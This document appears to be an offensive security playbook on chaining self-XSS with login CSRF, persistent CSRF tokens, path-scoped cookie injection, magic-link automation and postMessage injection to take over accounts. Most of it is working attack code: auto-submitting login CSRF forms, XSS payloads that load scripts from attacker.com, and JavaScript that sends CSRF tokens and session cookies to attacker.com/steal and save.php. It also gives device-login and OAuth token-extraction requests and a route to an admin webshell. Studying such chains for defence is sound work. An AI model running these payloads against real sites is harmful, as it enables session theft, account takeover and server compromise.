# Self-XSS Escalation to Account Takeover

## Overview

Self-XSS dismissed as unexploitable alone. Chained w/ login CSRF, persistent CSRF tokens, path-scoped cookie injection, magic link automation, or postMessage trust violations → full ATO.

Core pattern: force victim into attacker's session → execute attacker's payload → extract/abuse victim's session.

---

## Indicators of Vulnerability

| Signal | Implication |
|--------|-------------|
| Stored XSS firing only for account owner | Self-XSS — look for escalation chain |
| Login endpoint accepts POST without CSRF token | Login CSRF → force victim into attacker account |
| CSRF token doesn't rotate on login/logout | Stolen token remains valid after re-auth |
| `postMessage` handler injects payload into DOM without sanitization | Self-XSS vector via cross-window trust boundary |
| "Save Login" / "Remember this device" feature | Device-based session switching — no password required |
| "Quick Login" / magic link email feature | Triggerable programmatically as login CSRF substitute |
| GraphQL endpoint returns switchable device account list | Saved sessions enumerable via API |
| `/dialog/oauth` accepts first-party `client_id` | Long-lived token extraction possible post-compromise |
| Session cookie lacks `HttpOnly` | JS cookie theft via `document.cookie` feasible |
| Path-scoped cookies sent in path-specificity order | Double session cookie injection (PHP `$_COOKIE` first-occurrence rule) |
| Admin impersonation / "view as" feature | Alternative self-XSS trigger without login CSRF |

---

## Variant 1: Self-XSS + Login CSRF + Persistent CSRF Token → Email Change ATO

### Chain Summary

```
Login CSRF → victim enters attacker session → XSS fires → CSRF token stolen
→ victim returns to own session → stolen token still valid → email change → ATO
```

### Three-Bug Decomposition

| Bug | Severity Alone | Chained Severity |
|-----|----------------|-----------------|
| Self-XSS | Informational | Critical |
| CSRF on login endpoint | Low | Critical |
| Persistent (non-rotating) CSRF token | Medium | Critical |

### Step 1 — Store XSS Payload

```
attacker+<script src="https://attacker.com/exploit.js"></script>@xss.com
```

XSS fires on any session loading confirmation dialog or profile rendering for this account.

**Multi-session note:** If email confirmation blocks payload address for login, maintain two simultaneous attacker sessions. Change on session B triggers XSS on session A (same account, different tab) → payload active before victim arrives.

### Step 2 — Login CSRF Page

```html
<form action="https://target.example.com/login" method="POST">
  <input name="email" value="attacker@email.com">
  <input type="submit">
</form>
<script>document.forms[0].submit();</script>
```

### Step 3 — XSS Executes in Victim Context

```javascript
var csrf = document.querySelector('[name=csrf_token]').value;
new Image().src = 'https://attacker.com/steal?t=' + csrf;
```

### Step 4 — Use Stolen CSRF Token After Victim Re-authenticates

Token is device-bound and never rotated — remains valid after victim logs back into own account.

```http
POST /account/change-email HTTP/1.1
Host: target.example.com

csrf_token=<STOLEN>&new_email=attacker@attacker.com
```

### Verifying Persistent CSRF Tokens

1. Note CSRF token value
2. Log out
3. Log back in
4. Check if same token accepted — if yes, never rotates

---

## Variant 2: Self-XSS + Login CSRF + Path-Scoped Cookie Injection → Admin Execution

### Chain Summary

```
Self-XSS in attacker dashboard → Login CSRF → victim enters attacker session
→ JS sets path-scoped session cookie → victim logs out, re-authenticates as admin
→ navigates to dashboard path → path-scoped cookie takes precedence
→ attacker dashboard renders as admin → RCE via admin capability (e.g., plugin upload)
```

Browser/server mismatch:
- **Browser:** sends cookies ordered by path specificity — `/my/` cookie before `/` cookie
- **PHP:** `$_COOKIE` contains only **first occurrence** of duplicate cookie name

### Phase 1 — Embed Payload in Attacker Dashboard

```javascript
document.cookie = "MoodleSession=" + attackerCookie + "; path=/my/; expires=...";
document.cookie = "poisoned=1; path=/my/; expires=...";
```

Attacker's cookie server must respond with `Access-Control-Allow-Origin: *`.

### Phase 2 — Login CSRF to Trigger Payload

```html
<form action="http://target.example.com/login/index.php" method="POST">
  <input name="username" value="attacker" />
  <input name="password" value="Password1!" />
</form>
<script>document.forms[0].submit();</script>
```

### Phase 3 — Next Victim Login = XSS as Admin

1. Path-scoped cookie (`path=/my/`) sent first
2. Server uses attacker's session → renders attacker's dashboard
3. Attacker's malicious JS executes with victim's privilege level

### Phase 4 — RCE via Admin Capability

JS payload programmatically performs admin install flow (e.g., plugin ZIP upload/install) → webshell.

### Alternate Trigger: Admin Impersonation Feature

If login CSRF patched, path-scoped cookie attack works if admin uses "impersonate user" or "view as" to preview attacker's account.

### CVEs (Moodle reference)

- **CVE-2018-16854**: Login CSRF — fixed by adding CSRF token to login form
- **CVE-2019-3847**: Impersonation XSS — fixed by forcing `forceclean=true` in impersonated sessions

---

## Variant 3: Self-XSS + Quick Login Magic Link + Gmail API Automation

### Chain Summary

```
Store XSS payload in profile → programmatically request Quick Login magic link
→ Gmail API + Google Apps Script extracts link within 10-minute window
→ victim browser redirected to magic link → logs into attacker account → XSS fires
→ Google OAuth popup re-authenticates victim → XSS polls/exfiltrates victim session cookies
```

### Step 1 — Store XSS Payload

```html
<img/src/onerror='s=document.createElement("script");s.src="https://attacker.com/script.js";document.body.append(s);'>
```

### Step 2 — Malicious JavaScript (script.js)

```javascript
let exploitWindow = window.open(
    'https://accounts.google.com/o/oauth2/auth?redirect_uri=https://target.example.com/auth/google/callback&response_type=code&scope=email&client_id=CLIENT_ID&state={"redirect":"https://target.example.com/landingpage"}',
    "target",
    "width=600,height=400"
);

var checkClosed = setInterval(function() {
    navigator.sendBeacon('https://attacker.com/save.php',
        JSON.stringify({cookiex: exploitWindow.document.cookie}));
    if (exploitWindow.closed) {
        clearInterval(checkClosed);
        var cookies = document.cookie;
        navigator.sendBeacon('https://attacker.com/save.php',
            JSON.stringify({cookie: cookies}));
    }
}, 1000);
```

**Mechanism:** If victim already signed into Google, OAuth completes automatically. XSS context polls `exploitWindow.document.cookie` to extract victim session cookie.

**Requirement:** Session cookie must not have `HttpOnly`. If it does, use CSRF/GraphQL/OAuth extraction instead.

### Step 3 — Automated Quick Login Delivery

```javascript
function revokeLink(){
    var xhr = new XMLHttpRequest();
    xhr.open("POST", "https://target.example.com/api/multipass/account/quick_logins/login_token", true);
    xhr.withCredentials = true;
    xhr.send(JSON.stringify({"email":"attacker@gmail.com"}));
}

revokeLink();
setTimeout(() => {
    fetch("https://attacker.com/readEmail.php")
        .then(r => r.json())
        .then(data => window.location.href = data.link);
}, 5000);
```

`readEmail.php` calls Google Apps Script querying Gmail API for latest Quick Login email, returns extracted magic link.

### Limitations

- Requires session cookies without `HttpOnly`
- Requires victim already signed into Google for popup to auto-complete
- Quick Login expiry (~10 min) mitigated by Gmail API automation
- Victim must visit attacker's landing page

---

## Variant 4: Self-XSS + Payment Iframe postMessage Injection + Device Login + OAuth

### Chain Summary

```
Login CSRF → victim enters attacker session → Attacker's nonce enables billing endpoint
→ XSS in third-party payment provider relays postMessage to parent
→ Parent DOM injection → JS execution on main domain
→ GraphQL enumerates device-switchable accounts
→ Device-based login switches session to victim account (no password/2FA)
→ Blob URL persistence maintains execution context
→ First-party OAuth token extraction → long-lived API access
→ Fallback: Google OAuth popup → credential-less login via saved Google session
```

### Technique 4a — Self-XSS via Third-Party Payment Iframe postMessage

Billing endpoint embeds payment provider iframe. Parent registers `message` listener accepting provider's origin. On `learnMore` message type, injects payload directly into DOM.

**Self-XSS constraint bypass:** billing endpoint requires `user_id` and `nonce` server-generated for logged-in user. Login CSRF forces victim into attacker's session → attacker's own valid nonce reused.

### Technique 4b — GraphQL Device Account Enumeration

```http
POST /api/graphql/
Content-Type: application/x-www-form-urlencoded

__a=1&fb_dtsg={attacker_dtsg}&doc_id=3114557815333936&variables={}
```

Response contains form inputs for device-based login with pre-populated values for each saved account.

### Technique 4c — Device-Based Login Without Password or 2FA

```http
POST /login/device-based/login/
Content-Type: application/x-www-form-urlencoded
(credentials: include)

{extracted form parameters}
```

Switches active session to victim's account. No password, no 2FA, no user interaction.

### Technique 4d — Blob URL Persistence Across Session Transitions

```javascript
const blob = new Blob([payload_html], { type: "text/html" });
window.location.href = URL.createObjectURL(blob);
```

### Technique 4e — First-Party Access Token Extraction via OAuth Dialog

```http
POST /dialog/oauth
Content-Type: application/x-www-form-urlencoded
(credentials: include)

fb_dtsg={victim_dtsg}&client_id=124024574287414&redirect_uri=https://staticxx.facebook.com/x/connect/xd_arbiter/?version=46&response_type=token&force_confirmation=0&display=async&__a=1
```

---

## Validation and Impact Demonstration

### Confirming Login CSRF

```html
<form id="csrf" action="https://target.example.com/login" method="POST">
  <input name="email" value="attacker@attacker.com">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### Impact Tiers

| Chain Elements | Impact |
|---------------|--------|
| Self-XSS only | No impact to other users |
| Self-XSS + Login CSRF | JS execution in victim's browser as attacker's session |
| + Persistent CSRF token | CSRF-based action on victim's real account |
| + Path-scoped cookie injection | Persistent cross-session XSS execution |
| + Device-based login | Full session switch without credentials |
| + First-party OAuth token | Persistent API-level account access |
| + Admin privileges at execution | RCE via platform admin capabilities |

---

## Key Takeaways

1. **Self-XSS is never isolated.** Always investigate login CSRF, CSRF token rotation, path-scoped cookie behaviour, and impersonation features in parallel.
2. **Login endpoints are under-protected.** "Logging in doesn't change state" misconception — it changes who is authenticated, enabling all downstream chains.
3. **CSRF tokens must rotate on session changes.** Device-bound token never rotated can be pre-stolen, used after victim re-authenticates.
4. **Browser cookie ordering is primitive.** Path-specificity ordering consistent across Chrome/Firefox. Combined with PHP `$_COOKIE` first-occurrence pattern (and equivalents), enables double-session injection without server-side bug beyond login CSRF.
5. **"Save Login" / device session features bypass all auth factors.** Once JS executes with saved accounts, those accounts switchable without password or 2FA.
6. **Third-party iframes inherit trust.** `postMessage` handler injecting content from trusted-origin iframe must sanitize payload.
7. **Magic links and Quick Login are programmatic login CSRF.** Any feature sending auth link to email can be triggered server-side and automated via Gmail API.
8. **`HttpOnly` is not complete mitigation.** If JS can make authenticated requests (CSRF, GraphQL, OAuth token extraction), session-level control achievable without `document.cookie`.
